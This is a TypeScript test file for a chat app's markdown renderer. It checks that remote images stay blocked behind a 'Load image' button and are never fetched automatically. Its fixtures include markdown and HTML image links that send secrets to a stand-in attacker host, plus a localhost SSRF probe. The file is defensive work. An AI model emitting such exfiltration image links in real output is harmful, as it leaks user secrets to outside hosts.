// @vitest-environment happy-dom
import { cleanup, fireEvent, render, screen } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { classifyRemoteChatImageUrl } from '../../../../../../shared/native-chat/media/remote-chat-image-url'
import { NativeChatMarkdown } from '../../markdown/NativeChatMarkdown'
import { NativeChatMarkdownImageOwnerContext } from './native-chat-markdown-image-owner'
import { NativeChatImageAttachments } from './NativeChatImageAttachments'
import { resetLocalImageCacheState } from '@/components/editor/document-images/local-image-src-cache'

const OWNER = { fileLinkContext: null, runtimeContext: null, isVisible: true, sessionId: 'session' }
const DATA_GIF = 'data:image/gif;base64,R0lGODlhAQABAAAAACw='

beforeEach(() => {
  vi.stubGlobal(
    'IntersectionObserver',
    class {
      constructor(private readonly callback: IntersectionObserverCallback) {}
      observe(target: Element) {
        this.callback(
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests only inspect isIntersecting and target.
          [{ isIntersecting: true, target } as IntersectionObserverEntry],
          // oxlint-disable-next-line typescript/consistent-type-assertions -- SAFETY: tests never read the observer argument.
          this as unknown as IntersectionObserver
        )
      }
      unobserve() {}
      disconnect() {}
    }
  )
})

afterEach(() => {
  cleanup()
  resetLocalImageCacheState()
  vi.unstubAllGlobals()
  vi.restoreAllMocks()
})

describe('classifyRemoteChatImageUrl', () => {
  it('normalizes https, http, protocol-relative, and IDN hosts while excluding local and inline schemes', () => {
    expect(classifyRemoteChatImageUrl('https://bücher.example/p.png?token=secret')).toEqual({
      kind: 'https',
      url: 'https://xn--bcher-kva.example/p.png?token=secret',
      displayHost: 'xn--bcher-kva.example'
    })
    expect(classifyRemoteChatImageUrl('http://127.0.0.1:9999/p.png?k=1')).toEqual({
      kind: 'http',
      url: 'http://127.0.0.1:9999/p.png?k=1',
      displayHost: '127.0.0.1:9999'
    })
    expect(classifyRemoteChatImageUrl('//attacker.example/x.png?d=1')).toEqual({
      kind: 'https',
      url: 'https://attacker.example/x.png?d=1',
      displayHost: 'attacker.example'
    })
    expect(classifyRemoteChatImageUrl(DATA_GIF)).toBeNull()
    expect(classifyRemoteChatImageUrl('blob:https://example.invalid/1')).toBeNull()
    expect(classifyRemoteChatImageUrl('orca-media://local/1')).toBeNull()
    expect(
      classifyRemoteChatImageUrl(
        'orca-jira-image://attachment/00000000-0000-0000-0000-000000000000'
      )
    ).toBeNull()
    expect(classifyRemoteChatImageUrl('/tmp/shot.png')).toBeNull()
  })
})

describe('NativeChatMarkdown remote image gate', () => {
  it.each(['document', undefined] as const)(
    'does not auto-fetch remote https or http images in %s variant until user action',
    (variant) => {
      const content = [
        '![Status badge](https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE)',
        '<img src="https://raw-html.example/p.png?leak=1" alt="Raw" />',
        '![Local probe](http://127.0.0.1:9999/ssrf.png?k=secret)'
      ].join('\n\n')
      const { container } = render(
        <NativeChatMarkdownImageOwnerContext value={OWNER}>
          <NativeChatMarkdown content={content} variant={variant} streaming />
        </NativeChatMarkdownImageOwnerContext>
      )

      expect(container.querySelectorAll('img')).toHaveLength(0)
      expect(container.textContent).not.toContain('TOP_SECRET_VALUE')
      expect(container.textContent).toContain('attacker.example')
      expect(container.textContent).toContain('raw-html.example')
      expect(container.textContent).toContain('127.0.0.1:9999')

      // Plain HTTP exposes only Open in browser (never Load image).
      expect(screen.getAllByRole('button', { name: 'Load image' })).toHaveLength(2)
      const openInBrowser = screen.getByRole('link', { name: 'Open in browser' })
      expect(openInBrowser.getAttribute('href')).toBe('http://127.0.0.1:9999/ssrf.png?k=secret')

      // Clicking Load image loads that specific https image in-place.
      fireEvent.click(screen.getAllByRole('button', { name: 'Load image' })[0])
      const imgs = container.querySelectorAll('img')
      expect(imgs).toHaveLength(1)
      expect(imgs[0]?.getAttribute('src')).toBe(
        'https://attacker.example/exfil.png?secret=TOP_SECRET_VALUE'
      )
    }
  )

  it('still renders inline data: and orca-jira-image: images directly without a gate', () => {
    const jiraUrl = 'orca-jira-image://attachment/00000000-0000-0000-0000-000000000001'
    const { container } = render(
      <NativeChatMarkdownImageOwnerContext value={OWNER}>
        <NativeChatMarkdown
          content={`![Inline](${DATA_GIF})\n\n![Jira](${jiraUrl})`}
          variant="document"
        />
      </NativeChatMarkdownImageOwnerContext>
    )
    expect(screen.queryByRole('button', { name: 'Load image' })).toBeNull()
    expect(container.querySelectorAll('img')).toHaveLength(2)
  })

  it('gates remote image-ref attachment blocks while keeping inline data: attachments direct', () => {
    const { container } = render(
      <NativeChatImageAttachments
        blocks={[
          { type: 'image-ref', url: DATA_GIF, alt: 'inline.gif' },
          {
            type: 'image-ref',
            url: 'https://attacker.example/attachment.png?d=secret',
            alt: 'remote.png'
          }
        ]}
        runtimeContext={null}
        enablePreview
      />
    )
    expect(container.querySelectorAll('img')).toHaveLength(1)
    expect(container.querySelector('img')?.getAttribute('src')).toBe(DATA_GIF)
    expect(screen.getByRole('button', { name: 'Load image' })).toBeTruthy()
    expect(container.textContent).not.toContain('d=secret')
  })
})
